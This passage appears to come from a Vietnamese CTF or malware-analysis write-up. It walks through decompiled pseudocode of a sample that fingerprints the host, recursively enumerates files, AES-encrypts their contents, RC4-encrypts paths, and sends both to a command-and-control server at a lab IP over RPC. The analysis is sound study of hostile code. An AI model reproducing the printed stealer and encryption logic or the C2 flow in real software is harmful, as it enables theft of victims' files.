    v12 = (void (__stdcall *)(_DWORD, __m128 *, _DWORD, _DWORD))off_18E4018;
    off_18E4018(*(_DWORD *)(v2 - 10576), v9, 0, 0, v2 - 10568, v2 - 10560, 131097, v2 - 10576);
    v13 = pMalloc(26);
    v14 = (__m128 *)v13;
    if ( v13 )
    {
      n16_1 = 0;
      v16 = v13 + 25;
      if ( (v14 > (__m128 *)&unk_18E6129 || v16 < (unsigned int)&xmmword_18E6110)
        && (v14 > (__m128 *)&unk_18E60C5 || v16 < (unsigned int)&xmmword_18E60AC) )
      {
        n16_1 = 16;
        *v14 = _mm_xor_ps((__m128)xmmword_18E6110, (__m128)xmmword_18E60AC);
      }
      do
      {
        v14->m128_i8[n16_1] = *((_BYTE *)&xmmword_18E6110 + n16_1) ^ *((_BYTE *)&xmmword_18E60AC + n16_1);
        ++n16_1;
      }
      while ( n16_1 < 0x1A );
    }
    v12(*(_DWORD *)(v2 - 10576), v14, 0, 0);
    *(_DWORD *)(v2 - 10560) = 32;
    v17 = pMalloc(19);
    v18 = (__m128 *)v17;
    if ( v17 )
    {
      n16_2 = 0;
      v20 = v17 + 18;
      if ( (v18 > (__m128 *)&unk_18E6202 || v20 < (unsigned int)&xmmword_18E61F0)
        && (v18 > (__m128 *)&unk_18E623E || v20 < (unsigned int)&xmmword_18E622C) )
      {
        n16_2 = 16;
        *v18 = _mm_xor_ps((__m128)xmmword_18E61F0, (__m128)xmmword_18E622C);
      }
      do
      {
        v18->m128_i8[n16_2] = *((_BYTE *)&xmmword_18E61F0 + n16_2) ^ *((_BYTE *)&xmmword_18E622C + n16_2);
        ++n16_2;
      }
      while ( n16_2 < 0x13 );
    }
    v12(*(_DWORD *)(v2 - 10576), v18, 0, 0);
    off_18E4010(*(_DWORD *)(v2 - 10576));
  }
  if ( !off_18E4050(v2 - 10556, v2 - 10572) )
  {
    v21 = (int **)(v2 - 10556);
    while ( 1 )
    {
      n6 = v21[104];
      if ( n6 == (int *)6 || n6 == (int *)71 )
        break;
      v21 = (int **)*v21;
      if ( !v21 )
        goto LABEL_46;
    }
    v23 = *((unsigned __int8 *)v21 + 409);
    v24 = *((unsigned __int8 *)v21 + 408);
    v25 = *((unsigned __int8 *)v21 + 407);
    *(_DWORD *)(v2 - 10580) = *((unsigned __int8 *)v21 + 406);
    v26 = *((unsigned __int8 *)v21 + 405);
    v27 = *((unsigned __int8 *)v21 + 404);
    *(_DWORD *)(v2 - 10584) = v26;
    *(_DWORD *)(v2 - 10588) = v27;
    v28 = ::pMalloc(30);
    v29 = (__m128 *)v28;
    if ( v28 )
    {
      n16_3 = 0;
      v31 = v28 + 29;
      if ( (v29 > (__m128 *)&unk_18E6149 || v31 < (unsigned int)&xmmword_18E612C)
        && (v29 > (__m128 *)&unk_18E6221 || v31 < (unsigned int)&xmmword_18E6204) )
      {
        n16_3 = 16;
        *v29 = _mm_xor_ps((__m128)xmmword_18E612C, (__m128)xmmword_18E6204);
      }
      do
      {
        v29->m128_i8[n16_3] = *((_BYTE *)&xmmword_18E612C + n16_3) ^ *((_BYTE *)&xmmword_18E6204 + n16_3);
        ++n16_3;
      }
      while ( n16_3 < 0x1E );
    }
    sprintf(
      v2 - 28,
      24,
      (int)v29,
      *(_DWORD *)(v2 - 10588),
      *(_DWORD *)(v2 - 10584),
      *(_DWORD *)(v2 - 10580),
      v25,
      v24,
      v23);
    pMalloc = ::pMalloc;
  }
LABEL_46:
  v32 = *(_DWORD *)(v2 - 10564);
  v33 = *(_DWORD *)(v2 - 10568);
  v34 = pMalloc(23);
  v35 = (__m128 *)v34;
  if ( v34 )
  {
    n16_4 = 0;
    v37 = v34 + 22;
    if ( (v35 > (__m128 *)&unk_18E610E || v37 < (unsigned int)&xmmword_18E60F8)
      && (v35 > (__m128 *)&unk_18E61EE || v37 < (unsigned int)&xmmword_18E61D8) )
    {
      n16_4 = 16;
      *v35 = _mm_xor_ps((__m128)xmmword_18E60F8, (__m128)xmmword_18E61D8);
    }
    do
    {
      v35->m128_i8[n16_4] = *((_BYTE *)&xmmword_18E60F8 + n16_4) ^ *((_BYTE *)&xmmword_18E61D8 + n16_4);
      ++n16_4;
    }
    while ( n16_4 < 0x17 );
  }
  sprintf(
    *(_DWORD *)(v2 - 10596),
    256,
    (int)v35,
    *(_DWORD *)(v2 - 10592),
    v2 - 188,
    v2 - 124,
    v33,
    v32,
    v2 - 60,
    v2 - 28);
  return ((int (__thiscall *)(int))unk_18E2988)(v2 ^ *(_DWORD *)(v2 - 4));
}
```
![image](https://hackmd.io/_uploads/r1uaeRlczl.png)

Giải mã các chuỗi thì thấy nó lấy : 
`SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion`
`CurrentMajorVersionNumber`
`CurrentMinorVersionNumber`
`CurrentBuildNumber`
mac_format :`%02X:%02X:%02X:%02X:%02X:%02X'`
Lấy username, computer name, registry, network adapter.
Cuối cùng ghép lại n: fingerprint_format : `%s-%s@%s-%lu.%lu.%s-%s`
![image](https://hackmd.io/_uploads/rJQ-GAgqGl.png)
Sau khi lấy xong sẽ tiến hành sha256 cái fingerprint này., lưu vào `pbData`
![image](https://hackmd.io/_uploads/HkmlKBZqMg.png)
Sau đó chương trình  qua hàm ` emuarate_target` để duyệt đệ quy thư mục và trả về danh sách file có thể mở được.
```cpp=
int __thiscall emuarate_target1(unsigned int *this)
{
  unsigned int n64; // esi
  int n256; // edi
  const char *v5; // eax
  int v6; // eax
  int v7; // eax
  HANDLE FileA; // eax
  int v9; // eax
  int v10; // [esp+3Ch] [ebp-878h]
  BOOL NextFileA; // [esp+40h] [ebp-874h]
  const char *v12; // [esp+44h] [ebp-870h]
  _DWORD v13[3]; // [esp+48h] [ebp-86Ch]
  struct _WIN32_FIND_DATAA lpFindFileData_; // [esp+448h] [ebp-46Ch] BYREF
  CHAR FileName[264]; // [esp+588h] [ebp-32Ch] BYREF
  _BYTE v16[12]; // [esp+690h] [ebp-224h] BYREF
  _BYTE hFindFile[520]; // [esp+69Ch] [ebp-218h] BYREF

  n64 = 0;
  v13[0] = 0;
  *this = 0;
  if ( (int)FindFirstFileA(0, 0) < 0 )
    return 0;
  v13[0] = off_F8416C(v16);
  n256 = 1;
  do
  {
    v5 = (const char *)v13[--n256];
    v12 = v5;
    ((void (*)(_BYTE *, int, const char *, ...))sprintf)(&hFindFile[252], 260, "%s\\*", v5);
    NextFileA = FindNextFileA(&hFindFile[252], &lpFindFileData_);
    if ( NextFileA != -1 )
    {
      do
      {
        v6 = strcmp(lpFindFileData_.cFileName, ".");
        if ( v6 )
          v6 = v6 < 0 ? -1 : 1;
        if ( v6 )
        {
          v7 = strcmp(lpFindFileData_.cFileName, "..");
          if ( v7 )
            v7 = v7 < 0 ? -1 : 1;
          if ( v7 )
          {
            ((void (*)(CHAR *, int, const char *, ...))sprintf)(FileName, 260, "%s\\%s", v12, lpFindFileData_.cFileName);
            if ( (lpFindFileData_.dwFileAttributes & FILE_WRITE_EA) != 0 )
            {
              if ( n256 < 256 )
                v13[n256++] = off_F8416C(FileName);
            }
            else
            {
              FileA = CreateFileA(FileName, 0x80000000, FILE_READ_DATA, 0, OPEN_EXISTING, FILE_READ_ATTRIBUTES, 0);
              if ( FileA != (HANDLE)-1 )
              {
                off_F8405C(FileA);
                if ( *this >= n64 )
                {
                  if ( n64 )
                    n64 *= 2;
                  else
                    n64 = 64;
                  v9 = 4 * n64;
                  if ( !is_mul_ok(4u, n64) )
                    v9 = -1;
                  v10 = off_F840F4(v10, v9);
                }
                *(_DWORD *)(v10 + 4 * (*this)++) = off_F8416C(FileName);
              }
            }
          }
        }
      }
      while ( off_F84068(NextFileA, &lpFindFileData_) );
      off_F84078(NextFileA);
    }
    off_F840FC(v12);
  }
  while ( n256 > 0 );
  return v10;
}
```
Tiếp đến chương trình sẽ encrypt các file
```cpp=
// bad sp value at call has been detected, the output may be wrong!
int __cdecl encrypt_file(int *p_pbBinary, _DWORD *p_cbBinary)
{
  int v2; // ebx
  int v3; // edi
  __int128 *hFile_1; // edx
  const CHAR *lpFileName_1; // ecx
  int n2; // esi
  HCRYPTPROV phProv_1; // eax
  int v8; // ecx
  __int128 v9; // xmm0
  HANDLE FileA; // eax
  void *FileA_1; // esi
  DWORD FileSize; // eax
  bool v13; // cf
  int v14; // eax
  BOOL v15_1; // eax
  BOOL (__stdcall *CryptEncrypt)(HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE *, DWORD *, DWORD); // ecx
  BOOL Final; // edi
  DWORD NumberOfBytesRead_2; // esi
  int v19; // eax
  BOOL v20; // eax
  DWORD NumberOfBytesRead_3; // esi
  __int128 IV_1; // xmm0
  int v23; // edi
  int n44; // ecx
  BYTE *pbData_2; // eax
  const CHAR *lpFileName; // [esp+8h] [ebp-1078h]
  int v28; // [esp+Ch] [ebp-1074h]
  __int128 *hFile; // [esp+10h] [ebp-1070h]
  HANDLE hFilea; // [esp+10h] [ebp-1070h]
  int v31; // [esp+14h] [ebp-106Ch]
  BYTE pbData[4]; // [esp+18h] [ebp-1068h] BYREF
  int n26128; // [esp+1Ch] [ebp-1064h]
  int n32; // [esp+20h] [ebp-1060h]
  __int128 v35; // [esp+24h] [ebp-105Ch]
  __int128 v36; // [esp+34h] [ebp-104Ch]
  BYTE pbBuffer[4]; // [esp+44h] [ebp-103Ch] BYREF
  int v38; // [esp+48h] [ebp-1038h]
  DWORD NumberOfBytesRead; // [esp+4Ch] [ebp-1034h] BYREF
  HCRYPTPROV phProv; // [esp+50h] [ebp-1030h] BYREF
  HCRYPTKEY phKey; // [esp+54h] [ebp-102Ch] BYREF
  DWORD NumberOfBytesRead_1; // [esp+58h] [ebp-1028h] BYREF
  _BYTE Buffer[4096]; // [esp+5Ch] [ebp-1024h] BYREF
  unsigned int v44; // [esp+105Ch] [ebp-24h]
  int v45; // [esp+1060h] [ebp-20h]
  int v46; // [esp+1064h] [ebp-1Ch]
  int n3; // [esp+1068h] [ebp-18h]
  BYTE IV[16]; // [esp+106Ch] [ebp-14h] BYREF

  ((void (*)(void))unk_F837F0)();
  v2 = 0;
  v3 = 0;
  hFile = hFile_1;
  lpFileName = lpFileName_1;
  n2 = 0;
  phProv = 0;
  phKey = 0;
  v31 = 0;
  v28 = 0;
  do
  {
    phProv_1 = ::phProv;
    if ( !::phProv )
    {
      // ;0xf0000000 -> CRYPT_VERIFYCONTEXT
      if ( !CryptAcquireContextW(&::phProv, 0, 0, 1u, 0xF0000000) )
        goto LABEL_36;
      phProv_1 = ::phProv;
    }
    if ( !CryptGenRandom(phProv_1, 8u, pbBuffer) )// 8 byte ngẫu nhiên
LABEL_36:
      ExitProcess(1u);
    v8 = v38;
    *(_DWORD *)&IV[8 * n2] = *(_DWORD *)pbBuffer;
    *(_DWORD *)&IV[8 * n2++ + 4] = v8;
  }
  while ( n2 < 2 );                             // 2 vòng lặp
  ((void (__cdecl *)(BYTE *, _DWORD, int))unk_F8366D)(&pbData[1], 0, 43);
  *(_WORD *)pbData = 0x208;                     // PLAINTEXTKEYBLOB
  n26128 = 0x6610;
  n32 = 32;
  v9 = *hFile;
  *(_DWORD *)&IV[4] = 0;
  *(_DWORD *)IV = 0;
  n3 = 3;
  v46 = 0;
  v45 = 0;
  v35 = v9;
  v44 = 0x80000000;
  v36 = hFile[1];
  FileA = CreateFileA(lpFileName, 0x80000000, 0, 0, OPEN_EXISTING, 0, 0);// lấy file
  FileA_1 = FileA;
  hFilea = FileA;
  if ( FileA == (HANDLE)-1 )
    goto LABEL_24;
  FileSize = GetFileSize(FileA, 0);             // lấy kích thước
  v13 = __CFADD__(FileSize, 48);
  v14 = FileSize + 48;
  if ( v13 )
    v14 = -1;
  v2 = malloc1(v14);
  // ;0xf0000000 -> CRYPT_VERIFYCONTEXT
  if ( !v2
    || !CryptAcquireContextW(&phProv, 0, 0, 0x18u, 0xF0000000)// AES.
    || !CryptImportKey(phProv, pbData, 0x2Cu, 0, 0, &phKey)// đọc pbData
    || !CryptSetKeyParam(phKey, KP_IV, IV, 0) ) // 16 byte ngẫu nhiên từ pbData_1
  {
    goto LABEL_24;
  }
  v15_1 = ReadFile(FileA_1, Buffer, 0x1000u, &NumberOfBytesRead, 0);// đọc file từng khối 0x1000
  CryptEncrypt = ::CryptEncrypt;
  if ( v15_1 )
  {
    do
    {
      if ( !NumberOfBytesRead )
        break;
      NumberOfBytesRead_1 = NumberOfBytesRead;
      Final = NumberOfBytesRead < 0x1000;
      if ( !CryptEncrypt(phKey, 0, Final, 0, Buffer, &NumberOfBytesRead_1, 0x1010) )// encrypt
        goto LABEL_24;
      NumberOfBytesRead_2 = NumberOfBytesRead_1;
      ((void (__cdecl *)(int, _BYTE *, DWORD))copy)(v2 + v31, Buffer, NumberOfBytesRead_1);
      v31 += NumberOfBytesRead_2;
      v19 = v28;
      FileA_1 = hFilea;
      if ( Final )
        v19 = 1;
      v28 = v19;
      v20 = ReadFile(hFilea, Buffer, 0x1000u, &NumberOfBytesRead, 0);
      CryptEncrypt = ::CryptEncrypt;
    }
    while ( v20 );                              // duyệt các file
    v3 = v31;
    if ( v28 )
      goto LABEL_23;
  }
  NumberOfBytesRead_1 = 0;
  if ( !CryptEncrypt(phKey, 0, 1, 0, Buffer, &NumberOfBytesRead_1, 4112) )
  {
LABEL_24:
    v23 = 0;
    goto LABEL_25;
  }
  NumberOfBytesRead_3 = NumberOfBytesRead_1;
  ((void (__cdecl *)(int, _BYTE *, DWORD))copy)(v3 + v2, Buffer, NumberOfBytesRead_1);
  v3 += NumberOfBytesRead_3;
  FileA_1 = hFilea;
LABEL_23:
  IV_1 = *(_OWORD *)IV;
  *p_pbBinary = v2;
  *(_OWORD *)(v3 + v2) = IV_1;                  // IV ghép vào ciphertext
  v2 = 0;
  *p_cbBinary = v3 + 16;
  v23 = 1;
LABEL_25:
  n44 = 44;
  pbData_2 = pbData;
  do
  {
    *pbData_2++ = 0;
    --n44;
  }
  while ( n44 );
  if ( v2 )
    free(v2);
  if ( phKey )
    off_F84000(phKey);
  if ( phProv )
    off_F8400C(phProv, 0);
  if ( FileA_1 != (void *)-1 )
    off_F8405C(FileA_1);
  return v23;
}
```
Sau khi liệt kê các file , chương trình tiến hành encrypt từng file 1, tạo 16 byte ngẫu nhiên( đây là IV), lấy file size, đọc từng file theo từng chunk 0x100 byte, tiến hành AES với IV, key là 44 bytes `pbData` ( là cái sha256 + 12 byte header), rồi nhét IV vào mỗi cuối tệp.
![image](https://hackmd.io/_uploads/HkTMJuWqzg.png)
Sau khi mã hóa aes xong, chương trình base64  .
![image](https://hackmd.io/_uploads/SJU5m_Z5Mx.png)
Rồi rc4 tên path với key từ fingerprint, tiếp tục base64.
Cuối cùng gửi 2 thông tin lên server
## Tổng quan logic payload
```
Loader -> manual map payload
Bypass anti-debug 
RPC C2 192.168.255.130:4444
Diffie-Hellman sinh shared secret
Fingerprint máy
SHA256 ra AES/RC4 key
Enumerate Desktop files
Encrypt file content bằng CryptoAPI/AES
RC4 encrypt file path bằng SystemFunction032
Base64
Gửi qua RPC
```
## Parse pcap